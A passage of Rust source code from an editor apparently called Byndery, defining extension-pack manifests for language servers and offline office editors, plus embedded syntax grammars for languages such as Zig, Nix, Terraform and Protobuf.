            runtime_mode: Some("external-binary".into()),
            tags: Some(sv(&["LSP", "Rust", "Cargo", "Macros"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                lsp: Some(vec![PackLspSpec {
                    id: "rust-analyzer".into(),
                    name: "rust-analyzer".into(),
                    command: "rust-analyzer".into(),
                    args: Vec::new(),
                    language_ids: vec!["rust".into()],
                    extensions: vec!["rs".into()],
                    root_markers: vec!["Cargo.toml".into()],
                    install_command: Some("rustup component add rust-analyzer".into()),
                    homepage: Some("https://rust-analyzer.github.io/".into()),
                }]),
                ..Default::default()
            },
            health_check: Some(vec![LSP_CONFIG_FILE.into()]),
        },
        // 14. lang-go
        PackManifest {
            id: "lang-go".into(),
            name: "Go Intelligence (gopls)".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Type checking, completions, hover documentation, and go-to-definition for Go modules via gopls.".into(),
            description: "Connects Byndery over stdio JSON-RPC to the official Go language server (gopls) for multi-package Go analysis, diagnostics, and symbol navigation.".into(),
            license: "BSD-3-Clause".into(),
            homepage: "https://pkg.go.dev/golang.org/x/tools/gopls".into(),
            official: true,
            publisher: Some("Byndery · Go Tools".into()),
            highlights: Some(sv(&[
                "Official gopls server integration for multi-package Go modules",
                "Live compile-time type checking, vet diagnostics, and signature help",
                "Hover documentation, completions, Go to Definition, and Workspace Rename",
                "Auto-discovers go.mod project roots",
            ])),
            usage_tips: Some(vec![
                tip("Navigate packages & interfaces", "Press F12 for Go to Definition, Shift+F12 for References, and F2 to rename symbols.", Some("F12"), Some("editor-intelligence")),
                tip("Install gopls once", "Run `go install golang.org/x/tools/gopls@latest` and ensure `$(go env GOPATH)/bin` is on PATH.", None, None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence & LSP", "editor-intelligence", None),
            ]),
            runtime_mode: Some("external-binary".into()),
            tags: Some(sv(&["LSP", "Go", "Modules", "Diagnostics"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                lsp: Some(vec![PackLspSpec {
                    id: "gopls".into(),
                    name: "gopls".into(),
                    command: "gopls".into(),
                    args: Vec::new(),
                    language_ids: vec!["go".into()],
                    extensions: vec!["go".into()],
                    root_markers: vec!["go.mod".into()],
                    install_command: Some("go install golang.org/x/tools/gopls@latest".into()),
                    homepage: Some("https://pkg.go.dev/golang.org/x/tools/gopls".into()),
                }]),
                ..Default::default()
            },
            health_check: Some(vec![LSP_CONFIG_FILE.into()]),
        },
        // 15. lang-cpp
        PackManifest {
            id: "lang-cpp".into(),
            name: "C / C++ Intelligence (clangd)".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Semantic diagnostics, completions, hover types, and go-to-definition for C and C++ via clangd.".into(),
            description: "Connects Byndery over stdio JSON-RPC to clangd for C and C++ projects using compile_commands.json or CMake.".into(),
            license: "Apache-2.0 WITH LLVM-exception".into(),
            homepage: "https://clangd.llvm.org/".into(),
            official: true,
            publisher: Some("Byndery · LLVM clangd".into()),
            highlights: Some(sv(&[
                "Semantic C and C++ diagnostics, hover types, and completions via clangd",
                "Cross-header Go to Definition, Find References, and Workspace Rename",
                "Reads compile_commands.json and CMakeLists.txt for exact include paths and flags",
                "Low-overhead incremental indexing over stdio JSON-RPC",
            ])),
            usage_tips: Some(vec![
                tip("Export compile_commands.json", "Configure CMake with `-DCMAKE_EXPORT_COMPILE_COMMANDS=ON` for full header resolution.", None, Some("editor-intelligence")),
                tip("Jump between headers & sources", "Press F12 on any symbol or `#include` to navigate directly to its declaration.", Some("F12"), None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence & LSP", "editor-intelligence", None),
            ]),
            runtime_mode: Some("external-binary".into()),
            tags: Some(sv(&["LSP", "C", "C++", "CMake"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                lsp: Some(vec![PackLspSpec {
                    id: "clangd".into(),
                    name: "clangd".into(),
                    command: "clangd".into(),
                    args: Vec::new(),
                    language_ids: vec!["c".into(), "cpp".into()],
                    extensions: vec![
                        "c".into(),
                        "h".into(),
                        "cpp".into(),
                        "cc".into(),
                        "cxx".into(),
                        "hpp".into(),
                        "hh".into(),
                    ],
                    root_markers: vec!["compile_commands.json".into(), "CMakeLists.txt".into()],
                    install_command: Some("winget install LLVM.LLVM  # or brew install llvm / apt install clangd".into()),
                    homepage: Some("https://clangd.llvm.org/".into()),
                }]),
                ..Default::default()
            },
            health_check: Some(vec![LSP_CONFIG_FILE.into()]),
        },
        // 16. office-univer-sheets
        PackManifest {
            id: "office-univer-sheets".into(),
            name: "Univer Sheets".into(),
            version: "1.0.0".into(),
            kind: PackKind::OfficeEditor,
            summary: "Excel-class spreadsheet editor (.xlsx, .xlsm, .xlsb, .xls, .ods) with formulas, formatting, filters, and surgical Rust round-trip saving.".into(),
            description: "Installs the standalone offline Univer Sheets web extension into Byndery's local data directory. Supports multi-sheet workbooks, Excel formulas, cell styling, filters, sorting, conditional formatting, data validation, notes, tables, and non-destructive Rust .xlsx/.xlsm patching.".into(),
            license: "Apache-2.0".into(),
            homepage: "https://univer.ai/".into(),
            official: true,
            publisher: Some("Byndery · Univer".into()),
            highlights: Some(sv(&[
                "Offline Excel-class editor for .xlsx, .xlsm, .xlsb, .xls, and .ods workbooks",
                "Supports 400+ formulas, cell styling, filters, sorting, and conditional formatting",
                "Surgical Rust OOXML round-trip saving preserves untouched workbook XML parts",
                "Runs 100% locally in an isolated sandbox with zero cloud upload",
            ])),
            usage_tips: Some(vec![
                tip("Automatic workbook opening", "Supported `.xlsx`, `.xlsm`, `.xlsb`, `.xls`, and `.ods` files open automatically in Univer Sheets; press Ctrl+S to save cleanly on disk.", Some("Ctrl+S"), Some("editor-office")),
                tip("Switch views & hide watermarks", "Use the editor toolbar mode switcher to change between installed Office views, or toggle Hide Office Watermarks in Settings > Text Editor > Office Documents.", None, Some("editor-office")),
            ]),
            related_settings: Some(vec![
                rel_setting("Office Documents", "editor-office", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Office", "Excel", "Spreadsheets", "Offline"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: BYNDERY_REPO,
                        tag: PACKS_RELEASE_TAG,
                        asset: "byndery-office-univer-sheets-1.0.0-any.tar.zst",
                        filename: "byndery-office-univer-sheets-1.0.0-any.tar.zst",
                        sha256: "",
                        size: 2_460_794,
                        format: PackArchiveFormat::TarZst,
                        target_subdir: None,
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                editor_engine: Some(PackEditorEngineSpec {
                    id: "univer-sheets".into(),
                    name: "Univer Sheets".into(),
                    family: "workbook".into(),
                    extensions: sv(&["xlsx", "xlsm", "xlsb", "xls", "ods"]),
                    entry_html: "index.html".into(),
                    license_notice: None,
                }),
                ..Default::default()
            },
            health_check: Some(vec!["index.html".into(), "LICENSE".into()]),
        },
        // 17. office-umo-editor
        PackManifest {
            id: "office-umo-editor".into(),
            name: "Umo Editor".into(),
            version: "1.0.0".into(),
            kind: PackKind::OfficeEditor,
            summary: "Word-class paginated document editor (.docx, .docm, .dotx, .dotm, .doc, .odt, .rtf) powered by Umo Editor.".into(),
            description: "Installs the standalone offline Umo Editor web extension into Byndery's local data directory. Supports paginated and web layouts, rich formatting, tables, KaTeX math, Mermaid and ECharts diagrams, and local .docx/.doc/.odt/.rtf import and export.".into(),
            license: "MIT".into(),
            homepage: "https://editor.umodoc.com/".into(),
            official: true,
            publisher: Some("Byndery · UmoDoc".into()),
            highlights: Some(sv(&[
                "Paginated print and web document views for .docx, .doc, .odt, and .rtf files",
                "Rich toolbar with tables, headers/footers, KaTeX equations, and Mermaid/ECharts diagrams",
                "Lightweight MIT-licensed standalone bundle running completely offline",
                "Local document import and export without leaving your machine",
            ])),
            usage_tips: Some(vec![
                tip("Automatic document opening", "Supported `.docx`, `.docm`, `.dotx`, `.dotm`, `.doc`, `.odt`, and `.rtf` files open automatically in Umo Editor; press Ctrl+S to save.", Some("Ctrl+S"), Some("editor-office")),
                tip("Switch views & hide watermarks", "Use the editor toolbar mode switcher to change between installed Office views, or toggle Hide Office Watermarks in Settings > Text Editor > Office Documents.", None, Some("editor-office")),
            ]),
            related_settings: Some(vec![
                rel_setting("Office Documents", "editor-office", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Office", "Word", "Documents", "Offline"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: BYNDERY_REPO,
                        tag: PACKS_RELEASE_TAG,
                        asset: "byndery-office-umo-editor-1.0.0-any.tar.zst",
                        filename: "byndery-office-umo-editor-1.0.0-any.tar.zst",
                        sha256: "",
                        size: 3_009_147,
                        format: PackArchiveFormat::TarZst,
                        target_subdir: None,
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                editor_engine: Some(PackEditorEngineSpec {
                    id: "umo-editor".into(),
                    name: "Umo Editor".into(),
                    family: "document".into(),
                    extensions: sv(&["docx", "docm", "dotx", "dotm", "doc", "odt", "rtf"]),
                    entry_html: "index.html".into(),
                    license_notice: None,
                }),
                ..Default::default()
            },
            health_check: Some(vec!["index.html".into(), "LICENSE".into()]),
        },
        // 18. office-pptist
        PackManifest {
            id: "office-pptist".into(),
            name: "PPTist".into(),
            version: "1.0.0".into(),
            kind: PackKind::OfficeEditor,
            summary: "PowerPoint-class slide deck editor and presenter (.pptx, .pptm, .ppsx, .potx, .ppt, .odp) powered by PPTist.".into(),
            description: "Installs the standalone offline PPTist presentation editor into Byndery's local data directory. Supports rich slide canvas editing, shapes, tables, charts, speaker notes, presenter mode, and .pptx/.ppt import and export.".into(),
            license: "AGPL-3.0-only".into(),
            homepage: "https://github.com/pipipi-pikachu/PPTist".into(),
            official: true,
            publisher: Some("Byndery · PPTist".into()),
            highlights: Some(sv(&[
                "Offline canvas slide editor for .pptx, .pptm, .ppsx, .potx, .ppt, and .odp decks",
                "Supports vector shapes, tables, charts, slide themes, and speaker notes",
                "Includes fullscreen Presenter mode directly inside Byndery",
                "Runs locally with zero cloud conversion or external uploads",
            ])),
            usage_tips: Some(vec![
                tip("Automatic presentation opening", "Supported `.pptx`, `.pptm`, `.ppsx`, `.potx`, `.ppt`, and `.odp` decks open automatically in PPTist for editing or fullscreen Presenter mode.", Some("Ctrl+S"), Some("editor-office")),
                tip("Switch views & hide watermarks", "Use the editor toolbar mode switcher to change between installed Office views, or toggle Hide Office Watermarks in Settings > Text Editor > Office Documents.", None, Some("editor-office")),
            ]),
            related_settings: Some(vec![
                rel_setting("Office Documents", "editor-office", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Office", "PowerPoint", "Slides", "Offline"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: BYNDERY_REPO,
                        tag: PACKS_RELEASE_TAG,
                        asset: "byndery-office-pptist-1.0.0-any.tar.zst",
                        filename: "byndery-office-pptist-1.0.0-any.tar.zst",
                        sha256: "",
                        size: 1_718_881,
                        format: PackArchiveFormat::TarZst,
                        target_subdir: None,
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                editor_engine: Some(PackEditorEngineSpec {
                    id: "pptist".into(),
                    name: "PPTist".into(),
                    family: "presentation".into(),
                    extensions: sv(&["pptx", "pptm", "ppsx", "potx", "ppt", "odp"]),
                    entry_html: "index.html".into(),
                    license_notice: Some("PPTist is licensed under GNU AGPL-3.0-only. It installs as an optional standalone web extension in your local data directory; full license text and upstream source notice are included inside the pack.".into()),
                }),
                ..Default::default()
            },
            health_check: Some(vec!["index.html".into(), "LICENSE".into()]),
        },
        // 19. office-onlyoffice
        PackManifest {
            id: "office-onlyoffice".into(),
            name: "ONLYOFFICE Suite".into(),
            version: "1.0.1".into(),
            kind: PackKind::OfficeEditor,
            summary: "Full-fidelity 3-in-1 MS Office suite (Word, Excel, PowerPoint, ODF, RTF) powered by unmodified ONLYOFFICE Web Editors + local x2t-wasm.".into(),
            description: "Installs the unmodified offline ONLYOFFICE 3-in-1 editor suite into Byndery's local data directory. Handles massive multi-section Word documents, complex tables, Track Changes, Excel charts/formulas, PowerPoint decks, and local system fonts with lossless OOXML round-trip.".into(),
            license: "AGPL-3.0-only".into(),
            homepage: "https://www.onlyoffice.com/".into(),
            official: true,
            publisher: Some("Byndery · ONLYOFFICE".into()),
            highlights: Some(sv(&[
                "Unmodified 3-in-1 offline Word, Excel, and PowerPoint web editors with local x2t-wasm",
                "High-fidelity Canvas rendering for complex engineering specs, nested tables, and charts",
                "Supports Track Changes, multi-section headers/footers, and your installed OS fonts",
                "Lossless OOXML round-trip saving with optional watermark stripping",
            ])),
            usage_tips: Some(vec![
                tip("Open complex MS Office files", "Supported Word, Excel, PowerPoint, ODF, and RTF files open automatically for desktop-grade layout fidelity; press Ctrl+S to save.", Some("Ctrl+S"), Some("editor-office")),
                tip("Switch views & hide watermarks", "Use the editor toolbar mode switcher to change between ONLYOFFICE and other installed Office views, or toggle Hide Office Watermarks in Settings > Text Editor > Office Documents.", None, Some("editor-office")),
            ]),
            related_settings: Some(vec![
                rel_setting("Office Documents", "editor-office", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Office", "3-in-1 Suite", "High Fidelity", "Offline"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: BYNDERY_REPO,
                        tag: PACKS_RELEASE_TAG,
                        asset: "byndery-office-onlyoffice-1.0.1-any.tar.zst",
                        filename: "byndery-office-onlyoffice-1.0.1-any.tar.zst",
                        sha256: "018743963b743402de492a6981b1b52919ec5b9977f5293e6b29e69d7299becd",
                        size: 35_067_312,
                        format: PackArchiveFormat::TarZst,
                        target_subdir: None,
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                editor_engine: Some(PackEditorEngineSpec {
                    id: "onlyoffice".into(),
                    name: "ONLYOFFICE Suite".into(),
                    family: "suite".into(),
                    extensions: sv(&[
                        "docx", "docm", "dotx", "dotm", "doc", "odt", "rtf",
                        "xlsx", "xlsm", "xlsb", "xls", "ods",
                        "pptx", "pptm", "ppsx", "potx", "ppt", "odp",
                    ]),
                    entry_html: "index.html".into(),
                    license_notice: Some("ONLYOFFICE Desktop/Web Editors are licensed under GNU AGPL-3.0-only with Section 7 additional terms (preserving ONLYOFFICE branding and notices). It installs as an optional unmodified standalone web extension in your local data directory; full license text and upstream source notice are included inside the pack.".into()),
                }),
                ..Default::default()
            },
            health_check: Some(vec!["index.html".into(), "LICENSE".into()]),
        },
    ]
}

fn sv(items: &[&str]) -> Vec<String> {
    items.iter().map(|s| (*s).to_string()).collect()
}

fn tip(
    title: &str,
    detail: &str,
    shortcut: Option<&str>,
    settings_section: Option<&str>,
) -> PackUsageTip {
    PackUsageTip {
        title: title.into(),
        detail: detail.into(),
        shortcut: shortcut.map(String::from),
        settings_section: settings_section.map(String::from),
    }
}

fn rel_setting(label: &str, section: &str, query: Option<&str>) -> PackRelatedSetting {
    PackRelatedSetting {
        label: label.into(),
        section: section.into(),
        query: query.map(String::from),
    }
}

/// Embedded compact declarative grammar definitions materialized offline by
/// `lang-systems-infra` and `lang-domain-dsl` when installed.
fn embedded_language_grammar(id: &str) -> Option<DeclarativeGrammar> {
    match id {
        "zig" => Some(DeclarativeGrammar {
            id: "zig".into(),
            name: "Zig".into(),
            extensions: sv(&["zig"]),
            filenames: None,
            aliases: Some(sv(&["ziglang"])),
            line_comment: Some("//".into()),
            block_comment: None,
            keywords: Some(sv(&[
                "addrspace", "align", "allowzero", "and", "anyframe", "anytype", "asm", "async",
                "await", "break", "callconv", "catch", "comptime", "const", "continue", "defer",
                "else", "enum", "errdefer", "error", "export", "extern", "fn", "for", "if",
                "inline", "linksection", "noalias", "noinline", "nosuspend", "opaque", "or",
                "orelse", "packed", "pub", "resume", "return", "struct", "suspend", "switch",
                "test", "threadlocal", "try", "union", "unreachable", "usingnamespace", "var",
                "volatile", "while",
            ])),
            types: Some(sv(&[
                "i8", "u8", "i16", "u16", "i32", "u32", "i64", "u64", "i128", "u128", "isize",
                "usize", "c_char", "c_short", "c_ushort", "c_int", "c_uint", "c_long", "c_ulong",
                "c_longlong", "c_ulonglong", "c_longdouble", "f16", "f32", "f64", "f80", "f128",
                "bool", "anyopaque", "void", "noreturn", "type", "anyerror", "comptime_int",
                "comptime_float",
            ])),
            builtins: Some(sv(&[
                "@import", "@embedFile", "@as", "@intCast", "@floatCast", "@ptrCast", "@alignCast",
                "@bitCast", "@truncate", "@sizeOf", "@alignOf", "@offsetOf", "@typeInfo",
                "@typeName", "@TypeOf", "@hasDecl", "@hasField", "@field", "@compileError",
                "@compileLog", "@panic", "@src", "@This", "@min", "@max", "@abs", "@clz", "@ctz",
                "@popCount", "@memcpy", "@memset", "@atomicLoad", "@atomicStore", "@cmpxchgWeak",
                "@cmpxchgStrong",
            ])),
            constants: Some(sv(&["true", "false", "null", "undefined"])),
            operators: Some("+-*/%&|^~!<>?=:.".into()),
            string_delimiters: Some(sv(&["\"", "'"])),
            number_pattern: Some(
                r"^(?:0x[0-9a-fA-F_]+|0o[0-7_]+|0b[01_]+|\d[\d_]*(?:\.[\d_]+)?(?:[eEpP][+-]?\d[\d_]*)?)"
                    .into(),
            ),
            case_insensitive: None,
        }),
        "nix" => Some(DeclarativeGrammar {
            id: "nix".into(),
            name: "Nix".into(),
            extensions: sv(&["nix"]),
            filenames: None,
            aliases: Some(sv(&["nixos"])),
            line_comment: Some("#".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&[
                "assert", "else", "if", "in", "inherit", "let", "or", "rec", "then", "with",
            ])),
            types: Some(sv(&[
                "int", "float", "bool", "string", "path", "list", "set", "lambda", "derivation",
            ])),
            builtins: Some(sv(&[
                "builtins", "import", "derivation", "abort", "throw", "baseNameOf", "dirOf",
                "fetchTarball", "fetchGit", "fetchurl", "fromJSON", "toJSON", "toString", "toPath",
                "map", "filter", "foldl'", "attrNames", "attrValues", "hasAttr", "getAttr",
                "removeAttrs", "listToAttrs", "concatStringsSep", "concatLists", "concatMap",
                "elem", "elemAt", "length", "head", "tail", "readFile", "readDir", "pathExists",
                "isAttrs", "isBool", "isFloat", "isFunction", "isInt", "isList", "isNull",
                "isPath", "isString", "typeOf", "trace", "tryEval", "seq", "deepSeq",
                "mkDerivation", "callPackage",
            ])),
            constants: Some(sv(&["true", "false", "null"])),
            operators: Some("+-*/!=<>?&|@:.".into()),
            string_delimiters: Some(sv(&["\"", "''"])),
            number_pattern: Some(r"^\d+(?:\.\d+)?(?:[eE][+-]?\d+)?".into()),
            case_insensitive: None,
        }),
        "hcl" => Some(DeclarativeGrammar {
            id: "hcl".into(),
            name: "HCL / Terraform".into(),
            extensions: sv(&["tf", "tfvars", "hcl"]),
            filenames: None,
            aliases: Some(sv(&["terraform", "tf"])),
            line_comment: Some("#".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&[
                "resource", "data", "variable", "output", "locals", "module", "provider",
                "terraform", "required_providers", "required_version", "backend", "lifecycle",
                "provisioner", "connection", "dynamic", "content", "for", "in", "if", "else",
                "endif", "endfor", "moved", "import", "check", "assert", "precondition",
                "postcondition", "removed", "ephemeral",
            ])),
            types: Some(sv(&[
                "string", "number", "bool", "any", "list", "set", "map", "object", "tuple",
            ])),
            builtins: Some(sv(&[
                "abs", "alltrue", "anytrue", "base64decode", "base64encode", "can", "ceil",
                "chomp", "cidrhost", "cidrnetmask", "cidrsubnet", "coalesce", "coalescelist",
                "compact", "concat", "contains", "dirname", "distinct", "element", "file",
                "filebase64", "fileexists", "fileset", "flatten", "floor", "format", "formatlist",
                "indent", "index", "join", "jsondecode", "jsonencode", "keys", "length", "lookup",
                "lower", "max", "merge", "min", "nonsensitive", "one", "pathexpand", "range",
                "regex", "regexall", "replace", "reverse", "sensitive", "setintersection",
                "setproduct", "setsubtract", "setunion", "sha256", "slice", "sort", "split",
                "startswith", "endswith", "substr", "templatefile", "timestamp", "tolist", "tomap",
                "tonumber", "toset", "tostring", "trim", "trimprefix", "trimsuffix", "trimspace",
                "try", "upper", "values", "yamldecode", "yamlencode", "zipmap", "var", "local",
                "each", "count", "self", "path",
            ])),
            constants: Some(sv(&["true", "false", "null"])),
            operators: Some("+-*/%!=<>?&|:.".into()),
            string_delimiters: Some(sv(&["\""])),
            number_pattern: Some(r"^\d+(?:\.\d+)?(?:[eE][+-]?\d+)?".into()),
            case_insensitive: None,
        }),
        "just" => Some(DeclarativeGrammar {
            id: "just".into(),
            name: "Justfile".into(),
            extensions: sv(&["just"]),
            filenames: Some(sv(&["justfile", "Justfile", ".justfile"])),
            aliases: Some(sv(&["justfile"])),
            line_comment: Some("#".into()),
            block_comment: None,
            keywords: Some(sv(&[
                "alias", "export", "import", "mod", "set", "if", "else", "unexport",
            ])),
            types: Some(sv(&[
                "shell", "dotenv-load", "dotenv-filename", "dotenv-path", "dotenv-required",
                "fallback", "ignore-comments", "positional-arguments", "quiet", "tempdir",
                "unstable", "windows-shell", "windows-powershell", "allow-duplicate-recipes",
                "allow-duplicate-variables",
            ])),
            builtins: Some(sv(&[
                "arch", "os", "os_family", "num_cpus", "env", "env_var", "env_var_or_default",
                "invocation_directory", "invocation_directory_native", "justfile",
                "justfile_directory", "just_executable", "just_pid", "source_file",
                "source_directory", "quote", "replace", "replace_regex", "trim", "trim_start",
                "trim_end", "uppercase", "lowercase", "snakecase", "kebabcase", "uppercamelcase",
                "lowercamelcase", "titlecase", "join", "clean", "parent_directory", "file_name",
                "file_stem", "extension", "without_extension", "canonicalize", "path_exists",
                "sha256", "sha256_file", "blake3", "uuid", "semver_matches", "error", "style",
            ])),
            constants: Some(sv(&["true", "false"])),
            operators: Some("+=/!=~:@".into()),
            string_delimiters: Some(sv(&["\"", "'", "`"])),
            number_pattern: Some(r"^\d+(?:\.\d+)?".into()),
            case_insensitive: None,
        }),
        "cue" => Some(DeclarativeGrammar {
            id: "cue".into(),
            name: "CUE".into(),
            extensions: sv(&["cue"]),
            filenames: None,
            aliases: Some(sv(&["cuelang"])),
            line_comment: Some("//".into()),
            block_comment: None,
            keywords: Some(sv(&[
                "package", "import", "if", "for", "in", "let", "div", "mod", "quo", "rem",
            ])),
            types: Some(sv(&[
                "bool", "bytes", "float", "float32", "float64", "int", "int8", "int16", "int32",
                "int64", "uint", "uint8", "uint16", "uint32", "uint64", "uint128", "int128",
                "number", "rune", "string", "null",
            ])),
            builtins: Some(sv(&[
                "and", "or", "len", "close", "list", "math", "net", "path", "regexp", "strconv",
                "strings", "struct", "time", "tool", "uuid", "encoding", "json", "yaml",
            ])),
            constants: Some(sv(&["true", "false", "null", "_", "_|_"])),
            operators: Some("+-*/&|!=<>?:~.".into()),
            string_delimiters: Some(sv(&["\"", "'"])),
            number_pattern: Some(
                r"^(?:0[xX][0-9a-fA-F_]+|0[oO][0-7_]+|0[bB][01_]+|\d[\d_]*(?:\.[\d_]+)?(?:[eE][+-]?\d+)?[KMGTPEYZ]?i?)"
                    .into(),
            ),
            case_insensitive: None,
        }),
        "starlark" => Some(DeclarativeGrammar {
            id: "starlark".into(),
            name: "Starlark / Bazel".into(),
            extensions: sv(&["bzl", "bazel"]),
            filenames: Some(sv(&[
                "BUILD",
                "BUILD.bazel",
                "WORKSPACE",
                "WORKSPACE.bazel",
                "MODULE.bazel",
            ])),
            aliases: Some(sv(&["bazel", "bzl"])),
            line_comment: Some("#".into()),
            block_comment: None,
            keywords: Some(sv(&[
                "and", "as", "assert", "break", "class", "continue", "def", "del", "elif", "else",
                "for", "from", "if", "import", "in", "is", "lambda", "load", "not", "or", "pass",
                "return", "while", "with", "yield",
            ])),
            types: Some(sv(&[
                "bool", "dict", "int", "list", "string", "tuple", "depset", "struct", "Label",
                "File", "Target", "Provider",
            ])),
            builtins: Some(sv(&[
                "abs", "all", "any", "dir", "enumerate", "fail", "getattr", "hasattr", "hash",
                "len", "max", "min", "print", "range", "repr", "reversed", "sorted", "str", "type",
                "zip", "glob", "select", "package", "exports_files", "rule", "provider", "aspect",
                "repository_rule", "module_extension", "bazel_dep", "use_extension", "use_repo",
                "http_archive", "cc_library", "cc_binary", "cc_test", "py_library", "py_binary",
                "py_test", "go_library", "go_binary", "go_test", "rust_library", "rust_binary",
                "rust_test", "genrule", "filegroup", "alias", "config_setting", "attr", "ctx",
                "native",
            ])),
            constants: Some(sv(&["True", "False", "None"])),
            operators: Some("+-*/%&|^~!<>:=.".into()),
            string_delimiters: Some(sv(&["\"", "'"])),
            number_pattern: Some(
                r"^(?:0[xX][0-9a-fA-F_]+|0[oO][0-7_]+|0[bB][01_]+|\d[\d_]*(?:\.[\d_]+)?(?:[eE][+-]?\d+)?)"
                    .into(),
            ),
            case_insensitive: None,
        }),
        "typst" => Some(DeclarativeGrammar {
            id: "typst".into(),
            name: "Typst".into(),
            extensions: sv(&["typ"]),
            filenames: None,
            aliases: Some(sv(&["typ"])),
            line_comment: Some("//".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&[
                "let", "set", "show", "import", "include", "as", "if", "else", "for", "in",
                "while", "break", "continue", "return", "and", "or", "not", "context",
            ])),
            types: Some(sv(&[
                "auto", "none", "bool", "int", "float", "length", "angle", "ratio", "relative",
                "fraction", "color", "gradient", "stroke", "str", "bytes", "label", "datetime",
                "duration", "content", "array", "dictionary", "function", "arguments", "selector",
                "location", "module", "type", "version",
            ])),
            builtins: Some(sv(&[
                "text", "par", "heading", "strong", "emph", "raw", "link", "ref", "cite",
                "footnote", "figure", "table", "grid", "stack", "box", "block", "align", "pad",
                "place", "move", "scale", "rotate", "hide", "page", "pagebreak", "columns",
                "colbreak", "outline", "bibliography", "document", "counter", "state", "query",
                "locate", "measure", "layout", "style", "calc", "sym", "emoji", "rgb", "luma",
                "cmyk", "oklab", "oklch", "image", "line", "rect", "square", "ellipse", "circle",
                "polygon", "path", "curve", "math", "repr", "panic", "assert", "eval", "read",
                "json", "toml", "yaml", "xml", "csv", "cbor",
            ])),
            constants: Some(sv(&["true", "false", "none", "auto"])),
            operators: Some("+-*/=<>!&|:#@.$".into()),
            string_delimiters: Some(sv(&["\"", "`"])),
            number_pattern: Some(r"^\d+(?:\.\d+)?(?:pt|mm|cm|in|em|fr|%|deg|rad)?".into()),
            case_insensitive: None,
        }),
        "graphql" => Some(DeclarativeGrammar {
            id: "graphql".into(),
            name: "GraphQL".into(),
            extensions: sv(&["graphql", "gql"]),
            filenames: None,
            aliases: Some(sv(&["gql"])),
            line_comment: Some("#".into()),
            block_comment: None,
            keywords: Some(sv(&[
                "query", "mutation", "subscription", "fragment", "on", "type", "interface",
                "union", "enum", "input", "scalar", "schema", "extend", "implements", "directive",
                "repeatable",
            ])),
            types: Some(sv(&["Int", "Float", "String", "Boolean", "ID"])),
            builtins: Some(sv(&[
                "@deprecated", "@skip", "@include", "@specifiedBy", "@oneOf", "QUERY", "MUTATION",
                "SUBSCRIPTION", "FIELD", "FRAGMENT_DEFINITION", "FRAGMENT_SPREAD",
                "INLINE_FRAGMENT", "VARIABLE_DEFINITION", "SCHEMA", "SCALAR", "OBJECT",
                "FIELD_DEFINITION", "ARGUMENT_DEFINITION", "INTERFACE", "UNION", "ENUM",
                "ENUM_VALUE", "INPUT_OBJECT", "INPUT_FIELD_DEFINITION",
            ])),
            constants: Some(sv(&["true", "false", "null"])),
            operators: Some("!=|&:.$@".into()),
            string_delimiters: Some(sv(&["\""])),
            number_pattern: Some(r"^-?\d+(?:\.\d+)?(?:[eE][+-]?\d+)?".into()),
            case_insensitive: None,
        }),
        "prisma" => Some(DeclarativeGrammar {
            id: "prisma".into(),
            name: "Prisma".into(),
            extensions: sv(&["prisma"]),
            filenames: None,
            aliases: None,
            line_comment: Some("//".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&["datasource", "generator", "model", "enum", "type", "view"])),
            types: Some(sv(&[
                "String", "Boolean", "Int", "BigInt", "Float", "Decimal", "DateTime", "Json",
                "Bytes", "Unsupported",
            ])),
            builtins: Some(sv(&[
                "@id", "@default", "@unique", "@relation", "@map", "@updatedAt", "@ignore",
                "@@id", "@@unique", "@@index", "@@map", "@@schema", "@@ignore", "@@fulltext",
                "autoincrement", "cuid", "uuid", "ulid", "nanoid", "now", "dbgenerated", "env",
                "fields", "references", "onDelete", "onUpdate", "Cascade", "Restrict", "NoAction",
                "SetNull", "SetDefault",
            ])),
            constants: Some(sv(&["true", "false", "null"])),
            operators: Some("=?@[]".into()),
            string_delimiters: Some(sv(&["\""])),
            number_pattern: Some(r"^\d+(?:\.\d+)?".into()),
            case_insensitive: None,
        }),
        "protobuf" => Some(DeclarativeGrammar {
            id: "protobuf".into(),
            name: "Protocol Buffers".into(),
            extensions: sv(&["proto"]),
            filenames: None,
            aliases: Some(sv(&["proto", "proto3"])),
            line_comment: Some("//".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&[
                "syntax", "edition", "package", "import", "weak", "public", "option", "message",
                "enum", "service", "rpc", "returns", "stream", "oneof", "map", "repeated",
                "optional", "required", "reserved", "extensions", "extend", "group", "to", "max",
            ])),
            types: Some(sv(&[
                "double", "float", "int32", "int64", "uint32", "uint64", "sint32", "sint64",
                "fixed32", "fixed64", "sfixed32", "sfixed64", "bool", "string", "bytes",
            ])),
            builtins: Some(sv(&[
                "deprecated", "packed", "jstype", "default", "json_name", "allow_alias",
